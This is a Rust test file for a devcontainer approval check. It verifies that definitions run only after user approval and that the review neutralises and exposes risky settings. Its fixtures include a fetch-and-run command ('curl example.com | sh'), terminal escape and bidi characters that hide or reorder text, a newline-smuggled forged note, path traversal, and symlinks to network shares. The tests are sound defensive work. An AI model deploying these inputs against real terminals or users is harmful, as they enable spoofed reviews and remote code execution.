//! Approval: nothing in a definition is used until the user approved it, and they're shown what
//! it opens up.

use super::{scratch, write};
use crate::devcontainer::approval::check;
use crate::devcontainer::{Approvals, Checked, Config, Messages, Source};
use serde_json::json;
use std::os::windows::fs::{symlink_dir, symlink_file};
use std::path::Path;

/// A `devcontainer.json` and its Dockerfile.
type Definition = (&'static str, Option<&'static str>);

const TEMPLATE: Definition = (r#"{ "image": "template" }"#, None);
const OLD: Definition = (r#"{ "build": { "dockerfile": "Dockerfile" } }"#, Some("FROM old"));
const REFORMATTED: Definition = ("{ // why\n \"build\": { \"dockerfile\": \"Dockerfile\", }, }", Some("FROM old"));
const NEW_PROPERTY: Definition = (r#"{ "build": { "dockerfile": "Dockerfile" }, "init": true }"#, Some("FROM old"));
const NEW_DOCKERFILE: Definition = (r#"{ "build": { "dockerfile": "Dockerfile" } }"#, Some("FROM new"));

fn save(workspace: &Path, (json, dockerfile): Definition) -> Source {
    let config = workspace.join("devcontainer.json");
    write(&config, json);
    if let Some(dockerfile) = dockerfile {
        write(workspace.join("Dockerfile"), dockerfile);
    }
    Source::read(&config, workspace).unwrap()
}

#[test]
fn only_an_approved_definition_is_used() {
    // The definition approved before, the one on disk, the user's answer (`None` without a
    // terminal), whether they're asked, and the definition that's built.
    #[rustfmt::skip]
    let rows = [
        ("a new one can't run unasked",       None,      OLD,            None,        true,  None),
        ("nor when it's declined",            None,      OLD,            Some(false), true,  None),
        ("it runs once approved",             None,      OLD,            Some(true),  true,  Some(OLD)),
        ("our own template needs no asking",  None,      TEMPLATE,       None,        false, Some(TEMPLATE)),
        ("nor does an approved one",          Some(OLD), OLD,            None,        false, Some(OLD)),
        ("nor changed comments and layout",   Some(OLD), REFORMATTED,    None,        false, Some(REFORMATTED)),
        ("a change isn't used unasked",       Some(OLD), NEW_DOCKERFILE, None,        true,  Some(OLD)),
        ("nor when it's declined",            Some(OLD), NEW_DOCKERFILE, Some(false), true,  Some(OLD)),
        ("nor in devcontainer.json",          Some(OLD), NEW_PROPERTY,   Some(false), true,  Some(OLD)),
        ("it is once approved",               Some(OLD), NEW_DOCKERFILE, Some(true),  true,  Some(NEW_DOCKERFILE)),
    ];
    for (i, (rule, before, on_disk, answer, asks, built)) in rows.into_iter().enumerate() {
        let workspace = scratch(&format!("approval-{i}"));
        let approvals = Approvals::in_dir(workspace.join("approved"));
        if let Some(before) = before {
            approvals.approve(&save(&workspace, before)).unwrap();
        }
        let current = save(&workspace, on_disk);
        let mut asked = false;
        let checked = check(&approvals, &current, TEMPLATE.0, &workspace, &Messages::new(|_| {}), &mut |_| {
            asked = true;
            answer
        });
        let used = checked.ok().map(|checked| match checked {
            Checked::Unchanged | Checked::Approved => current,
            Checked::Declined(approved) | Checked::Kept(approved) => approved,
        });
        let used = used.map(|used| {
            let dockerfile = Config::from_source(&used, &workspace).unwrap().dockerfile().unwrap();
            (used.text, dockerfile.map(|d| d.text))
        });
        let built = built.map(|(json, dockerfile)| (json.to_string(), dockerfile.map(String::from)));
        assert_eq!((asked, used), (asks, built), "row {i}: {rule}");
    }
}

/// What the user is asked about `source`, which was never approved.
fn asked(root: &Path, source: &Source, workspace: &Path) -> String {
    let approvals = Approvals::in_dir(root.join("approved"));
    let mut asked = String::new();
    let _ = check(&approvals, source, TEMPLATE.0, workspace, &Messages::new(|_| {}), &mut |text| {
        asked = text.to_string();
        Some(false)
    });
    asked
}

#[test]
fn the_review_shows_what_the_definition_opens_up() {
    let root = scratch("review");
    let outside = root.join("outside");
    std::fs::create_dir_all(&outside).unwrap();
    // With characters that erase or reorder text, or start a line, wherever a definition can put
    // them.
    let definition = json!({
        "build": { "dockerfile": "x\u{1b}[2K/../Dockerfile", "context": "../outside" },
        "containerEnv": {
            "TOKEN": "${localEnv:LOCALAPPDATA}",
            "FORGED": "${localEnv:X\nnote: forged}",
            "KEY\u{9b}2K": "value\u{202e}",
        },
        "mounts": [{ "type": "bind", "source": outside, "target": "/outside" }],
        "forwardPorts": [5432],
        "postCreateCommand": "curl example.com | sh",
    });
    let workspace = root.join("app\u{2066}");
    write(workspace.join("devcontainer.json"), &definition.to_string());
    write(workspace.join("Dockerfile"), "FROM a\nRUN from-the-dockerfile\nRUN b \u{1b}[1A\u{1b}[2K\rRUN c");
    let source = Source::read(&workspace.join("devcontainer.json"), &workspace).unwrap();

    let asked = asked(&root, &source, &workspace);
    let review: Vec<&str> = asked.split('\n').map(str::trim_start).collect();
    let alters_text = |c: char| {
        (c.is_control() && c != '\t')
            || matches!(c, '\u{61c}' | '\u{200e}' | '\u{200f}' | '\u{2028}'..='\u{202e}' | '\u{2066}'..='\u{2069}')
    };
    let altered: Vec<_> = review.iter().filter(|line| line.contains(alters_text)).collect();
    assert!(altered.is_empty(), "a terminal would hide or reorder text: {altered:#?}");
    let notes = review.iter().filter(|line| line.starts_with("note: ")).count();
    assert_eq!(notes, 4, "the variable, the mount, the port and the build context: {review:#?}");
    for shown in ["LOCALAPPDATA", "5432", "curl example.com | sh", "RUN from-the-dockerfile"] {
        assert!(review.iter().any(|line| line.contains(shown)), "{shown}: {review:#?}");
    }
    let value = std::env::var("LOCALAPPDATA").unwrap();
    assert!(!review.iter().any(|line| line.contains(&value)), "a variable's value is shown: {review:#?}");
}

#[test]
fn no_network_share_is_read_before_approval() {
    let root = scratch("network");
    write(root.join("Dockerfile"), "FROM a");
    write(root.join("shared/Dockerfile"), "FROM shared");
    write(root.join("shared/devcontainer.json"), r#"{ "image": "a" }"#);
    // `shared`, through the share Windows has for each drive (`\\localhost\C$\...`). Where that
    // isn't available, the rows can't fail.
    let shared = root.join("shared");
    let share = format!(r"\\localhost\{}", shared.to_str().unwrap().replacen(':', "$", 1));

    let on_share = json!({ "build": { "dockerfile": format!(r"{share}\Dockerfile") } });
    let linked = json!({ "build": { "dockerfile": "Dockerfile" } });
    let mount = json!({ "image": "a", "mounts": ["type=bind,source=${localWorkspaceFolder}/link,target=/link"] });
    let context = json!({ "build": { "dockerfile": "../Dockerfile", "context": "link" } });
    // The definition in the workspace, a link in the workspace and what in the share it's to, and
    // whether the definition is refused (or else the review names the share).
    #[rustfmt::skip]
    let rows = [
        ("a Dockerfile on a share",        Some(on_share), None,                             true),
        ("a Dockerfile linked to one",     Some(linked),   Some(("Dockerfile", "Dockerfile")), true),
        ("a mount linked to one",          Some(mount),    Some(("link", "")),                 true),
        ("a definition linked to one",     None,           Some((".devcontainer", "")),        true),
        ("a build context linked to one",  Some(context),  Some(("link", "")),                 false),
    ];
    let mut broken = Vec::new();
    for (i, (rule, definition, link, refused)) in rows.into_iter().enumerate() {
        let workspace = root.join(format!("app-{i}"));
        std::fs::create_dir_all(&workspace).unwrap();
        if let Some(definition) = definition {
            write(workspace.join(".devcontainer.json"), &definition.to_string());
        }
        if let Some((name, target)) = link {
            let create = if shared.join(target).is_dir() { symlink_dir } else { symlink_file };
            match create(Path::new(&share).join(target), workspace.join(name)) {
                // Windows only lets administrators create links, unless it's in developer mode.
                Err(e) if e.raw_os_error() == Some(1314) => continue,
                created => created.unwrap(),
            }
        }
        // What a run does before it asks.
        let source = Config::workspace_folder(&workspace).ok().and_then(|folder| {
            let source = Source::read(&Config::find(&folder)?, &folder).ok()?;
            Config::from_source(&source, &folder).ok().map(|_| source)
        });
        let kept = match source {
            None => refused,
            Some(source) => !refused && asked(&root, &source, &workspace).contains(r"\\localhost\"),
        };
        if !kept {
            broken.push(rule);
        }
    }
    assert!(broken.is_empty(), "read before approval, or not shown in the review: {broken:#?}");
}
